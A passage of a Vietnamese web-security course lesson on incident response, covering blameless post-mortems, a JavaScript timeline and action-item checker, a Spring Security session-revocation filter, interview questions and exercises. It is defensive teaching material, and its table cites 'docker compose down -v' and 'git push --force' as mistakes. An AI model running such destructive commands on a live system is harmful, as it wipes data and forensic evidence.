<p><strong>"Không đổ lỗi" thực sự nghĩa là gì (và KHÔNG nghĩa là gì)?</strong> Không đổ lỗi <em>không phải</em> là "không ai chịu trách nhiệm". Nó xuất phát từ giả định mọi đồng đội đều hành động có thiện chí dựa trên công cụ và thông tin họ có lúc đó. Nếu bạn mắng mỏ hay phạt người lỡ commit tệp <code>.env</code> hay quên gọi hàm kiểm tra <code>sessionVersion</code> ở một route, bạn vừa dạy cả nhóm một bài học độc hại: <em>"lần sau thấy lỗi bảo mật thì giấu đi kẻo bị chửi!"</em> Thay vào đó, câu hỏi trung tâm là: <strong>"Vì sao hệ thống kỹ thuật của chúng ta lại cho phép một sai sót đơn lẻ của con người gây ra sự cố trên production?"</strong></p>
<p>Một bản rút kinh nghiệm tốt cho đội nhỏ chỉ dài 1–2 trang và luôn có đủ 4 phần rõ ràng:</p>
<ol>
<li><strong>Dòng thời gian UTC &amp; chỉ số đo lường:</strong> Tính rõ <strong>Dwell Time / MTTD</strong> (<em>Mean Time to Detect</em> — thời gian phát hiện, từ lúc bắt đầu tấn công tới lúc chuông kêu), <strong>MTTC</strong> (<em>Mean Time to Contain</em> — thời gian cách ly, từ lúc chuông kêu tới lúc chặn chảy máu) và <strong>MTTR</strong> (<em>Mean Time to Recover</em> — thời gian khôi phục, từ lúc chuông kêu tới lúc dịch vụ sạch hoạt động lại). Các con số này chỉ thẳng nút thắt thật sự đang nằm ở cảnh báo chậm, xoay khoá chậm hay deploy chậm.</li>
<li><strong>Chuỗi 5 Whys (5 câu hỏi Tại sao):</strong> Hỏi đào sâu qua khỏi lớp "dev quên" để chạm tới lớp lỗ hổng hệ thống ("không có middleware xác thực dùng chung, thiếu test hồi quy CI kiểm tra <code>401 SESSION_REVOKED</code>").</li>
<li><strong>Điều đã làm tốt &amp; chỗ mình gặp may:</strong> Ghi nhận cảm biến đã chạy đúng ("cảnh báo <code>401 &rarr; 200</code> kêu sau 4 phút!") và thừa nhận thẳng chỗ may mắn ("lần này xử lý nhanh chỉ vì tình cờ có một bạn thức khuya làm bài").</li>
<li><strong>Hành động khắc phục qua cổng kiểm chất lượng:</strong> Mọi hạng mục hành động (<strong>action item</strong>) BẮT BUỘC phải có <strong>người phụ trách (owner)</strong>, <strong>hạn chót (due date)</strong> và <strong>tiêu chí/bài test kiểm chứng (verification test)</strong>. Loại thẳng những câu chung chung kiểu <em>"nhắc anh em review code cẩn thận hơn"</em> — con người sẽ mệt và quên, còn test CI và pre-commit hook thì không.</li>
</ol>

<p>Demo 4 xây dựng công cụ dựng dòng thời gian post-mortem tự động tính MTTD/MTTC/MTTR từ mốc giờ UTC và tự động từ chối những hạng mục hành động chung chung không ngăn được lỗi quay lại:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-3-ung-pho/04-postmortem-timeline-builder.mjs</span>
<span class="tok-comment">// Công cụ dựng bản rút kinh nghiệm không đổ lỗi: tính Dwell/MTTD, MTTC, MTTR</span>
<span class="tok-comment">// và tự động loại bỏ các hạng mục hành động chung chung không ngăn được tái diễn.</span>

const incident = {
  id: 'INC-2026-1130-01',
  title: 'Stolen session remained valid after password change on export endpoint',
  events: [
    { ts: '2026-11-30T02:10:00Z', phase: 'ATTACK_START', note: 'First unauthorized request using stolen token sv=1' },
    { ts: '2026-11-30T02:14:00Z', phase: 'ALERT_FIRED', note: 'CRITICAL alert: anomalous export burst + IP change' },
    { ts: '2026-11-30T02:16:00Z', phase: 'TRIAGE_START', note: 'On-call engineer confirmed real incident and became IC' },
    { ts: '2026-11-30T02:18:00Z', phase: 'EVIDENCE_SAVED', note: 'Exported NDJSON logs + recorded SHA-256 checksum' },
    { ts: '2026-11-30T02:21:00Z', phase: 'CONTAINED', note: 'Blocked attacker IP, locked account, paused /api/invoices/export' },
    { ts: '2026-11-30T02:32:00Z', phase: 'KEYS_ROTATED', note: 'Rotated JWT signing key k1-&gt;k2 and dropped k1 immediately' },
    { ts: '2026-11-30T03:04:00Z', phase: 'RECOVERED', note: 'Deployed sessionVersion middleware fix + re-enabled export' },
  ],
  fiveWhys: [
    '1. Why did data leak? An attacker kept calling /api/invoices/export with a stolen token.',
    '2. Why did the stolen token still work after password reset? The export route did not check sessionVersion.',
    '3. Why did it skip sessionVersion? It parsed JWTs directly instead of using shared auth middleware.',
    '4. Why did that pass code review? No automated test checked that old tokens return 401 SESSION_REVOKED.',
    '5. Why was there no test? Our security checklist had no mandatory revocation regression test in CI.',
  ],
  proposedActions: [
    {
      id: 'ACT-01',
      title: 'Remind developers to be more careful in code reviews',
      owner: '',
      dueDate: '',
      verificationTest: '',
    },
    {
      id: 'ACT-02',
      title: 'Enforce shared sessionVersion middleware on all REST and refresh routes',
      owner: 'backend-lead',
      dueDate: '2026-12-03',
      verificationTest: 'npm test -- auth.revocation.test.mjs',
    },
    {
      id: 'ACT-03',
      title: 'Add CI regression test verifying 401 SESSION_REVOKED after password change',
      owner: 'qa-sec-dev',
      dueDate: '2026-12-04',
      verificationTest: 'GitHub Actions workflow security-regression passes on PR',
    },
    {
      id: 'ACT-04',
      title: 'Add feature kill-switch env flag and quarterly key-rotation drill on staging',
      owner: 'ops-oncall',
      dueDate: '2026-12-10',
      verificationTest: 'Staging drill completes rotation in under 15 minutes',
    },
  ],
};

function minutesBetween(isoA, isoB) {
  return Math.round((Date.parse(isoB) - Date.parse(isoA)) / 60_000);
}

const byPhase = Object.fromEntries(incident.events.map((e) =&gt; [e.phase, e.ts]));
const metrics = {
  dwellOrDetectMinutes: minutesBetween(byPhase.ATTACK_START, byPhase.ALERT_FIRED),
  timeToContainMinutes: minutesBetween(byPhase.ALERT_FIRED, byPhase.CONTAINED),
  timeToRotateKeysMinutes: minutesBetween(byPhase.ALERT_FIRED, byPhase.KEYS_ROTATED),
  timeToRecoverMinutes: minutesBetween(byPhase.ALERT_FIRED, byPhase.RECOVERED),
};

const VAGUE_ACTION_RE = /(be more careful|try harder|remind developers|pay attention)/i;

function auditActionItems(items) {
  return items.map((item) =&gt; {
    const reasons = [];
    if (VAGUE_ACTION_RE.test(item.title)) reasons.push('VAGUE_HUMAN_REMINDER');
    if (!item.owner) reasons.push('MISSING_OWNER');
    if (!item.dueDate) reasons.push('MISSING_DUE_DATE');
    if (!item.verificationTest) reasons.push('MISSING_VERIFICATION_TEST');
    return {
      id: item.id,
      status: reasons.length === 0 ? 'ACCEPTED' : 'REJECTED',
      reasons,
      title: item.title,
    };
  });
}

console.log(&#96;=== BLAMELESS POST-MORTEM: &#36;{incident.id} ===&#96;);
console.log('Title:', incident.title);
console.log('Metrics (minutes):', JSON.stringify(metrics));

console.log('&#92;n=== TIMELINE (UTC) ===');
for (const ev of incident.events) {
  console.log(&#96;  &#36;{ev.ts} | &#36;{ev.phase.padEnd(14)} | &#36;{ev.note}&#96;);
}

console.log('&#92;n=== 5 WHYS ROOT-CAUSE CHAIN ===');
for (const line of incident.fiveWhys) {
  console.log(' ', line);
}

console.log('&#92;n=== ACTION ITEM QUALITY GATE ===');
const audited = auditActionItems(incident.proposedActions);
for (const row of audited) {
  const detail = row.reasons.length ? &#96; (&#36;{row.reasons.join(', ')})&#96; : '';
  console.log(&#96;  &#36;{row.id} [&#36;{row.status}]&#36;{detail} -&gt; &#36;{row.title}&#96;);
}
const acceptedCount = audited.filter((r) =&gt; r.status === 'ACCEPTED').length;
const rejectedCount = audited.filter((r) =&gt; r.status === 'REJECTED').length;
console.log(&#96;SUMMARY: accepted=&#36;{acceptedCount} | rejected=&#36;{rejectedCount}&#96;);</code></pre>
<div class="out">=== BLAMELESS POST-MORTEM: INC-2026-1130-01 ===
Title: Stolen session remained valid after password change on export endpoint
Metrics (minutes): {"dwellOrDetectMinutes":4,"timeToContainMinutes":7,"timeToRotateKeysMinutes":18,"timeToRecoverMinutes":50}

=== TIMELINE (UTC) ===
  2026-11-30T02:10:00Z | ATTACK_START   | First unauthorized request using stolen token sv=1
  2026-11-30T02:14:00Z | ALERT_FIRED    | CRITICAL alert: anomalous export burst + IP change
  2026-11-30T02:16:00Z | TRIAGE_START   | On-call engineer confirmed real incident and became IC
  2026-11-30T02:18:00Z | EVIDENCE_SAVED | Exported NDJSON logs + recorded SHA-256 checksum
  2026-11-30T02:21:00Z | CONTAINED      | Blocked attacker IP, locked account, paused /api/invoices/export
  2026-11-30T02:32:00Z | KEYS_ROTATED   | Rotated JWT signing key k1-&gt;k2 and dropped k1 immediately
  2026-11-30T03:04:00Z | RECOVERED      | Deployed sessionVersion middleware fix + re-enabled export

=== 5 WHYS ROOT-CAUSE CHAIN ===
  1. Why did data leak? An attacker kept calling /api/invoices/export with a stolen token.
  2. Why did the stolen token still work after password reset? The export route did not check sessionVersion.
  3. Why did it skip sessionVersion? It parsed JWTs directly instead of using shared auth middleware.
  4. Why did that pass code review? No automated test checked that old tokens return 401 SESSION_REVOKED.
  5. Why was there no test? Our security checklist had no mandatory revocation regression test in CI.

=== ACTION ITEM QUALITY GATE ===
  ACT-01 [REJECTED] (VAGUE_HUMAN_REMINDER, MISSING_OWNER, MISSING_DUE_DATE, MISSING_VERIFICATION_TEST) -&gt; Remind developers to be more careful in code reviews
  ACT-02 [ACCEPTED] -&gt; Enforce shared sessionVersion middleware on all REST and refresh routes
  ACT-03 [ACCEPTED] -&gt; Add CI regression test verifying 401 SESSION_REVOKED after password change
  ACT-04 [ACCEPTED] -&gt; Add feature kill-switch env flag and quarterly key-rotation drill on staging
SUMMARY: accepted=3 | rejected=1</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — dừng lại ở câu "đã merge bản vá xong" hoặc vội tuyên bố "100% không bị ảnh hưởng" khi chưa kiểm log.</strong> Merge bản vá chỉ bảo vệ các request <em>từ nay về sau</em>, không xoá được hậu quả trước đó. Hãy nhớ lại sự cố tải tệp thật ngày 14/11/2026: sau khi vá code, các tệp tải lên trước đó vẫn nằm nguyên trên bucket với <code>Content-Type</code> cũ cho tới khi rà soát thủ công. Tương tự, tuyên bố "không lộ gì" khi chưa rà log truy cập và chưa kiểm xem kẻ xấu có tạo tài khoản admin lạ, cron job hay khoá SSH nào không sẽ biến một sự cố tưởng đã xong thành cửa hậu kéo dài.</p></div>

<h3>7. Cách làm đúng vs. cách làm chưa đủ mà nhiều người tưởng đủ</h3>
<table>
<thead>
<tr><th>Cách làm CHƯA ĐỦ (vá nhầm hay gặp)</th><th>Cách làm ĐÚNG (xử lý sự cố thật)</th></tr>
</thead>
<tbody>
<tr><td>Gõ ngay <code>docker compose down -v</code> hoặc khởi động lại VPS để "đuổi hacker ra".</td><td>Xuất log + <code>docker diff</code> + tính mã băm SHA-256 <em>trước</em>, rồi cách ly có mục tiêu (khoá tài khoản, chặn IP, ngắt riêng tuyến lỗi hoặc cô lập container mà không xoá).</td></tr>
<tr><td><code>git push --force</code> xoá commit lỡ chứa tệp <code>.env</code> và yên tâm rằng bí mật đã an toàn.</td><td>Coi mọi bí mật từng đẩy lên repo công khai đã bị bot cào trong vài giây: <strong>xoay sạch mọi bí mật lộ trước</strong>, thu hồi phiên, kiểm log truy cập trái phép, rồi mới dọn lịch sử Git và bật quét bí mật (<a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Bài 7.2</a>).</td></tr>
<tr><td>Sửa <code>JWT_SECRET</code> hay mật khẩu CSDL trong <code>.env</code> nhưng quên khởi động lại container, quên ngắt kết nối CSDL cũ hoặc quên xoay khoá phụ.</td><td>Tạo lại dịch vụ với biến môi trường mới, ngắt kết nối CSDL cũ, gỡ ngay <code>kid</code> bị lộ và tự gọi thử bằng token/khoá cũ xác nhận nhận về <code>401</code>/<code>403</code>.</td></tr>
<tr><td>Tăng <code>sessionVersion</code> lúc đổi mật khẩu nhưng quên kiểm tra nó ở các tuyến REST hoặc <code>/auth/refresh</code>.</td><td>Dùng một middleware xác thực duy nhất kiểm cả <code>sessionVersion</code> lẫn <code>accountLocked</code> trên mọi tuyến bảo vệ và đường gia hạn token, kèm test hồi quy CSDL.</td></tr>
<tr><td>Giấu nhẹm vụ lộ dữ liệu người dùng hoặc đăng "100% an toàn" khi còn chưa rà xong log.</td><td>Thông báo minh bạch ngay khi chốt phạm vi (cái gì lộ, cái gì không, đã sửa gì, người dùng cần làm gì), tuyệt đối không để lọt bí mật nội bộ/payload ra công khai và kiểm mốc báo cáo pháp lý sớm.</td></tr>
<tr><td>Kết thúc buổi họp rút kinh nghiệm bằng câu "nhắc anh em lần sau cẩn thận hơn".</td><td>Chạy phân tích 5 Whys không đổ lỗi và gắn chủ sở hữu, hạn chót cùng bài test CI hoặc rào chắn tự động cho từng hạng mục hành động.</td></tr>
</tbody>
</table>

<h3>8. Bên Spring Boot / Java thì sao? &amp; các biến thể nâng cao</h3>
<p>Khi đi thực tập OJT hoặc làm dự án doanh nghiệp với <a href="/courses/spring-boot">Spring Boot</a>, nguyên tắc cách ly và thu hồi phiên khẩn cấp hoàn toàn giống hệt — chỉ khác là bạn gắn nó gọn gàng vào chuỗi bộ lọc (filter chain) của Spring Security. Thay vì tin mù quáng JWT không trạng thái cho tới lúc hết hạn <code>exp</code>, bạn viết một bộ lọc <code>OncePerRequestFilter</code> gọn nhẹ (hoặc <code>OAuth2TokenValidator&lt;Jwt&gt;</code> tuỳ chỉnh) kiểm tra hai thứ trên mỗi request cần xác thực: (1) công tắc ngắt tính năng thời gian thực (<code>ContainmentFlagStore</code>, đọc từ Redis nếu chạy nhiều instance hoặc bean <code>AtomicBoolean</code> có setter nếu chạy trên một VPS) cho tuyến nhạy cảm, và (2) cặp <code>sessionVersion</code> + <code>locked</code> của người dùng lưu ở Redis/CSDL.</p>
<p><strong>Ba cái bẫy Spring Security mà đoạn mã dưới đây né sẵn:</strong> (1) <strong>KHÔNG gắn <code>@Component</code> lên <code>IncidentContainmentFilter</code></strong> — Spring Boot tự động đăng ký mọi bean <code>Filter</code> như servlet filter cấp ngoài, nằm <em>ngoài</em> <code>SecurityFilterChain</code>, nơi <code>SecurityContextHolder</code> thường chưa có <code>Authentication</code> hoặc đã bị xoá (<code>auth == null</code>), khiến bước kiểm <code>sessionVersion</code> bị bỏ qua âm thầm (lỗi <strong>fail-open</strong> cực nguy hiểm!). Thay vào đó, hãy khởi tạo bộ lọc trong <code>SecurityFilterChain</code> và gắn bằng <code>http.addFilterAfter(containmentFilter, BearerTokenAuthenticationFilter.class)</code>. (2) <strong>Đóng mặc định (fail-closed):</strong> loại trừ rõ các route công khai trong <code>shouldNotFilter</code>, còn mọi route <code>/api/**</code> cần xác thực mà không có <code>Jwt</code> hợp lệ thì trả thẳng <code>401</code>. (3) <strong>Ép kiểu claim số qua <code>Number</code>:</strong> bộ giải mã JSON có thể parse claim <code>sv</code> thành <code>Integer</code> hoặc <code>Long</code>, nên ép qua <code>Number</code> tránh lỗi <code>ClassCastException</code>.</p>
<p>Ghi chú cú pháp Java nhanh trước khi đọc đoạn mã: <code>OncePerRequestFilter</code> đảm bảo bộ lọc bảo mật chạy đúng một lần cho mỗi request HTTP; từ khoá <code>record</code> (Java 16+) khai báo lớp dữ liệu bất biến siêu gọn (<code>UserSecurityState</code>); còn <code>HttpServletResponse.SC_UNAUTHORIZED</code> và <code>SC_SERVICE_UNAVAILABLE</code> là hằng số chuẩn cho mã HTTP <code>401</code> và <code>503</code>. (Đoạn này không chạy trong bài; nó thực hiện hành vi cách ly tuyến và thu hồi phiên theo <code>sessionVersion</code> tương đương Demo 1 và Demo 2 ở trên.)</p>

<pre><code class="language-java"><span class="tok-comment">// IncidentContainmentFilter.java (minh hoạ Spring Boot 3 / Security 6, không chạy trong bài)</span>
import jakarta.servlet.FilterChain;
import jakarta.servlet.ServletException;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.core.Authentication;
import org.springframework.security.core.context.SecurityContextHolder;
import org.springframework.security.oauth2.jwt.Jwt;
import org.springframework.security.oauth2.server.resource.web.authentication.BearerTokenAuthenticationFilter;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.web.filter.OncePerRequestFilter;

import java.io.IOException;

<span class="tok-comment">// QUAN TRỌNG: KHÔNG gắn @Component, nếu không Spring Boot sẽ tự đăng ký như</span>
<span class="tok-comment">// servlet filter ngoài SecurityFilterChain khiến SecurityContextHolder rỗng (fail-open).</span>
public class IncidentContainmentFilter extends OncePerRequestFilter {

    public record UserSecurityState(boolean locked, long sessionVersion) {}

    public interface SessionStateStore {
        UserSecurityState findByUserId(String userId);
    }

    <span class="tok-comment">// Đọc/ghi cờ từ Redis khi chạy nhiều instance (hoặc bean AtomicBoolean dùng chung trên 1 VPS)</span>
    public interface ContainmentFlagStore {
        boolean isInvoiceExportEnabled();
        void setInvoiceExportEnabled(boolean enabled);
    }

    private final SessionStateStore stateStore;
    private final ContainmentFlagStore flagStore;

    public IncidentContainmentFilter(SessionStateStore stateStore, ContainmentFlagStore flagStore) {
        this.stateStore = stateStore;
        this.flagStore = flagStore;
    }

    @Override
    protected boolean shouldNotFilter(HttpServletRequest request) {
        String uri = request.getRequestURI();
        return !uri.startsWith("/api/") || uri.startsWith("/api/auth/login") || uri.equals("/api/health");
    }

    @Override
    protected void doFilterInternal(
            HttpServletRequest request,
            HttpServletResponse response,
            FilterChain filterChain) throws ServletException, IOException {

        <span class="tok-comment">// Cách ly Bậc 2 có mục tiêu: chỉ tạm ngắt đúng tuyến xuất dữ liệu đang bị hại</span>
        if ("/api/invoices/export".equals(request.getRequestURI()) &amp;&amp; !flagStore.isInvoiceExportEnabled()) {
            writeJsonError(response, HttpServletResponse.SC_SERVICE_UNAVAILABLE, "FEATURE_DISABLED_CONTAINMENT");
            return;
        }

        <span class="tok-comment">// Thu hồi khẩn cấp Bậc 1 (fail-closed): tuyến /api/** cần xác thực bắt buộc phải có Jwt hợp lệ</span>
        Authentication auth = SecurityContextHolder.getContext().getAuthentication();
        if (auth == null || !(auth.getPrincipal() instanceof Jwt jwt)) {
            writeJsonError(response, HttpServletResponse.SC_UNAUTHORIZED, "UNAUTHORIZED");
            return;
        }

        <span class="tok-comment">// Claim JSON "sv" có thể được parse thành Integer hoặc Long — luôn ép kiểu qua Number</span>
        Object rawSv = jwt.getClaim("sv");
        if (!(rawSv instanceof Number svNumber)) {
            writeJsonError(response, HttpServletResponse.SC_UNAUTHORIZED, "SESSION_REVOKED");
            return;
        }

        long tokenSv = svNumber.longValue();
        UserSecurityState state = stateStore.findByUserId(jwt.getSubject());
        if (state == null || state.locked() || tokenSv != state.sessionVersion()) {
            writeJsonError(response, HttpServletResponse.SC_UNAUTHORIZED, "SESSION_REVOKED");
            return;
        }

        filterChain.doFilter(request, response);
    }

    private void writeJsonError(HttpServletResponse response, int status, String code) throws IOException {
        response.setStatus(status);
        response.setContentType("application/json");
        response.getWriter().write("{&#92;"error&#92;":&#92;"" + code + "&#92;"}");
    }
}

@Configuration
class SecurityConfig {
    @Bean
    SecurityFilterChain apiSecurity(
            HttpSecurity http,
            IncidentContainmentFilter.SessionStateStore stateStore,
            IncidentContainmentFilter.ContainmentFlagStore flagStore) throws Exception {
        IncidentContainmentFilter containmentFilter = new IncidentContainmentFilter(stateStore, flagStore);
        return http
                .oauth2ResourceServer(oauth2 -&gt; oauth2.jwt(jwt -&gt; {}))
                .authorizeHttpRequests(auth -&gt; auth
                        .requestMatchers("/api/auth/login", "/api/health").permitAll()
                        .requestMatchers("/api/**").authenticated())
                .addFilterAfter(containmentFilter, BearerTokenAuthenticationFilter.class)
                .build();
    }
}</code></pre>

<p>Còn với <strong>xoay khoá không gián đoạn</strong> trong Spring Security OAuth2 Resource Server, khi dùng JWT khoá bất đối xứng (RS256/ES256) phát hành qua điểm cuối <strong>JWKS</strong> (<code>/.well-known/jwks.json</code>), việc xoay theo <code>kid</code> diễn ra gần như tự động: đăng khoá công khai mới cạnh khoá cũ trong giai đoạn chuyển tiếp, hoặc gỡ bỏ ngay <code>kid</code> bị lộ và xoá cache JWKS khi cần thu hồi khẩn cấp.</p>

<p><strong>Bốn biến thể nâng cao mà phỏng vấn hay hỏi sâu:</strong></p>
<ul>
<li><strong>Scenario Playbooks (5 sổ tay 1 trang bắt buộc phải có):</strong> Ngay cả đội 2 người cũng nên giữ sẵn 5 tệp markdown ngắn trong repo vận hành riêng tư: (1) <em>Lộ bí mật / đẩy nhầm <code>.env</code> lên Git</em>, (2) <em>Nghi chiếm tài khoản người dùng hoặc admin</em>, (3) <em>Nghi SQLi/RCE đang chạy trên container web</em>, (4) <em>Gói npm độc hại</em> (<a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Bài 8.2</a>), và (5) <em>Mã độc tống tiền hoặc bị xoá trắng CSDL</em> (học ngay ở <a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Bài 9.4</a>).</li>
<li><strong>Tabletop Exercises &amp; Game Days (Diễn tập trên giấy &amp; diễn tập xoay khoá):</strong> Một cuốn sổ tay chưa từng đem ra chạy thử chỉ là tiểu thuyết lúc 2 giờ sáng. Dành 45 phút mỗi quý trên môi trường staging giả lập <em>"<code>DATABASE_URL</code> và <code>JWT_SECRET</code> vừa bị lộ — xoay cả hai và kiểm chứng token cũ chết"</em> sẽ lòi ra ngay chỗ thiếu quyền, dịch vụ bị quên hay tài liệu lỗi thời trước khi kẻ xấu thật tìm ra.</li>
<li><strong>Out-of-Band Communication (Kênh liên lạc ngoài luồng):</strong> Điều gì xảy ra nếu chính tài khoản Slack hay Google Workspace của công ty là thứ vừa bị chiếm? Các đội chuyên nghiệp luôn có kênh dự phòng độc lập (như nhóm Signal/số điện thoại riêng hoặc tài khoản quản trị dự phòng) để không bàn kế hoạch vây bắt ngay trước mắt kẻ tấn công.</li>
<li><strong>Chain of Custody &amp; Kho bằng chứng bất biến (WORM — Write Once Read Many / Object Lock):</strong> Giải quyết trực tiếp giới hạn ở Mục 3 (nơi kẻ xấu trên VPS bị chiếm có thể sửa cả log lẫn <code>SHA256SUMS.txt</code> cục bộ), các đội trưởng thành sao lưu ảnh chụp log và ổ đĩa thẳng sang bucket khoá ghi một lần (<strong>WORM / Object Lock</strong>) kèm mã SHA-256 lưu tách máy và nhật ký ai đã chạm vào bằng chứng lúc nào — yếu tố sống còn khi làm việc với cơ quan điều tra, bảo hiểm an ninh mạng hoặc kiểm toán khách hàng lớn.</li>
</ul>

<h3>Ở công ty làm thế nào</h3>
<p>Bạn không cần ngân sách tập đoàn mới xử lý sự cố bài bản — các đội kỹ thuật nhỏ chỉ cần mượn 20% thực hành nhẹ nhất từ SRE và an ninh mạng là đã gánh được 80% rủi ro:</p>
<ul>
<li><strong>Hai vai trò rõ ràng ngay cả khi đội chỉ có 2–3 người:</strong> Trong sự cố <code>SEV-1</code>/<code>SEV-2</code>, một người làm <strong>Incident Commander (người điều phối)</strong> (cầm checklist, phân việc, gửi cập nhật trạng thái, ngăn hai người cùng lúc khởi động lại CSDL) và người còn lại làm <strong>Operations Lead / Scribe (kỹ thuật thực thi &amp; ghi chép)</strong> (chạy lệnh cách ly và dán từng mốc UTC + mã SHA-256 vào biên bản sự cố).</li>
<li><strong>Danh mục bí mật (Secret Inventory) đặt ngay cạnh tài liệu hạ tầng:</strong> Mỗi khoá có đúng một dòng ghi: <em>tên biến, nơi sinh khoá, container/job CI nào đang đọc nó, lệnh xoay chính xác, và cách kiểm chứng khoá cũ đã chết</em>.</li>
<li><strong>Họp rút kinh nghiệm trong vòng 48–72 giờ:</strong> Cả đội dành 30 phút đi lại dòng thời gian cùng nhau, biến mọi điểm yếu hệ thống thành ticket có test CI đi kèm và cập nhật lại runbook để lần sau ai trực cũng xử lý nhanh gấp đôi. Để học chuyên sâu hơn về trực chiến SRE và điều tra số, xem thêm khoá <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a> và <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"10 phút trước một thành viên trong nhóm lỡ push tệp <code>.env</code> chứa <code>DATABASE_URL</code>, <code>JWT_SECRET</code> và khoá bí mật Stripe lên kho GitHub công khai. Hãy nêu đúng thứ tự xử lý của bạn?"</strong><br><em>Gợi ý trả lời ngắn:</em> Coi toàn bộ bí mật đã bị lộ ngay lập tức — bot tự động cào commit công khai trong vài giây và <code>git push --force</code> không xoá được bản sao kẻ khác đã kéo về. Bước 1: <strong>xoay ngay mọi bí mật bị lộ</strong> (đổi mật khẩu CSDL + ngắt kết nối cũ, đổi <code>JWT_SECRET</code> và gỡ ngay khoá cũ để thu hồi phiên, xoay khoá Stripe) và kiểm chứng khoá cũ trả <code>401</code>/<code>403</code>. Bước 2: rà log CSDL, app và Stripe trong khoảng thời gian lộ để xem có truy cập trái phép không và lưu giữ log đó. Bước 3: dọn lịch sử Git, bật GitHub Secret Scanning + pre-commit <code>gitleaks</code>, rồi làm post-mortem không đổ lỗi để lỗi không thể lặp lại.</li>
<li><strong>"Container API Docker trên VPS đang có dấu hiệu bị tấn công. Vì sao lệnh đầu tiên của bạn KHÔNG nên là <code>docker compose down</code> hay khởi động lại máy chủ?"</strong><br><em>Gợi ý trả lời ngắn:</em> Dừng hoặc xoá container trước khi chụp bằng chứng sẽ làm mất log chưa kịp đẩy ra ngoài, trạng thái tiến trình trong RAM và thay đổi tệp (<code>docker diff</code>), khiến bạn không thể biết cửa vào hay dữ liệu bị ảnh hưởng. Hơn nữa, khởi động lại không làm vô hiệu khoá bị lộ hay vá lỗ hổng. Thứ tự đúng là: chụp log + mã băm SHA-256 trước, cách ly có mục tiêu (khoá tài khoản bị hại, chặn IP, tạm ngắt tuyến lỗi hoặc cô lập container khỏi mạng công khai), sau đó mới xoay khoá và vá từ bản build sạch.</li>
<li><strong>"Xoay khoá hai chìa không gián đoạn (dual-key rotation với <code>kid</code>) khác gì với thu hồi khoá khẩn cấp? Khi nào dùng từng cách?"</strong><br><em>Gợi ý trả lời ngắn:</em> Xoay khoá không gián đoạn dùng khi bảo trì định kỳ và chưa có dấu hiệu lộ: ký token mới bằng <code>k2</code> nhưng tạm giữ <code>k1</code> trong tập xác minh cho tới khi token cũ tự hết hạn để người dùng không bị văng đăng xuất. Thu hồi khẩn cấp dùng khi nghi khoá đã rơi vào tay kẻ xấu: xoá ngay <code>k1</code> khỏi tập xác minh (kèm tăng <code>sessionVersion</code> / xoá refresh token), chấp nhận người dùng thật đăng nhập lại một lần để cắt đứt quyền truy cập của kẻ xấu ngay lập tức.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy <code>node chay/sec-9-3-ung-pho/01-containment-and-evidence.mjs</code> và quan sát đủ 4 pha: rút dữ liệu trước cách ly, kiểm tra mã băm SHA-256 bắt được việc sửa trộm IP, cách ly có mục tiêu chặn cả IP gốc lẫn phiên thiết bị thứ hai chưa xoá lẻ trong khi <code>minh@labflow.demo</code> vẫn nhận <code>200 OK</code> ở <code>/api/profile</code>. Sau đó, thêm một user thứ ba <code>u-admin</code> có phiên hợp lệ và xác minh thao tác cách ly <code>u-victim</code> không làm ảnh hưởng tới phiên lành mạnh khác.</li>
<li>Chạy <code>node chay/sec-9-3-ung-pho/02-key-rotation-and-revocation.mjs</code>. Đối chiếu Stage 1 (<code>/api/broken/me</code> vẫn trả <code>200</code> vs <code>/api/safe/me</code> trả <code>401 SESSION_REVOKED</code>), Stage 2 (xoay hai khoá <code>k1</code> + <code>k2</code>) và Stage 3 (gỡ khẩn cấp <code>k1</code>). Tiếp theo, tự viết thêm Stage 4 xoay mượt <code>k2 &rarr; k3</code> mà token <code>k2</code> hiện tại của <code>u-101</code> vẫn trả <code>200 OK</code>.</li>
<li>Chạy <code>node chay/sec-9-3-ung-pho/03-incident-triage-and-comms.mjs</code>. Quan sát cách <code>validatePublicDraft</code> bắt đủ 4 lỗi trong <code>badDraft</code>. Thêm một kịch bản mới có <code>secretLeaked: true</code> nhưng <code>dataExfiltrated: false</code> (ví dụ lộ khoá API nhưng chưa có dữ liệu người dùng bị rút) và xác nhận <code>classifyIncident</code> xếp đúng mức <code>SEV-2</code>.</li>
<li>Chạy <code>node chay/sec-9-3-ung-pho/04-postmortem-timeline-builder.mjs</code>. Xem vì sao <code>ACT-01</code> bị <code>auditActionItems</code> từ chối. Thay <code>ACT-01</code> bằng một rào chắn kỹ thuật cụ thể (ví dụ cài pre-commit <code>gitleaks</code> kèm đủ <code>owner</code>, <code>dueDate</code> và <code>verificationTest</code>) rồi chạy lại cho tới khi in ra <code>SUMMARY: accepted=4 | rejected=0</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> Cả 4 script thoát sạch với mã 0 trên máy bạn, Stage 4 trong script 02 chứng minh chuyển tiếp <code>k2 &rarr; k3</code> không gián đoạn, kịch bản mới ở script 03 phân loại đúng <code>SEV-2</code>, và script 04 in đúng <code>SUMMARY: accepted=4 | rejected=0</code>. Bước tiếp theo: nếu kẻ xấu xoá trắng CSDL hoặc mã hoá toàn bộ VPS bằng mã độc tống tiền thì sao — học tiếp <a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Bài 9.4 — Sao lưu và tư duy chống mã độc tống tiền</a>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Incident Commander — IC (Người điều phối sự cố)</span><span class="v">Một người duy nhất cầm nhịp quyết định, phân công việc và gửi cập nhật trong sự cố để các thành viên không giẫm chân nhau.</span></div>
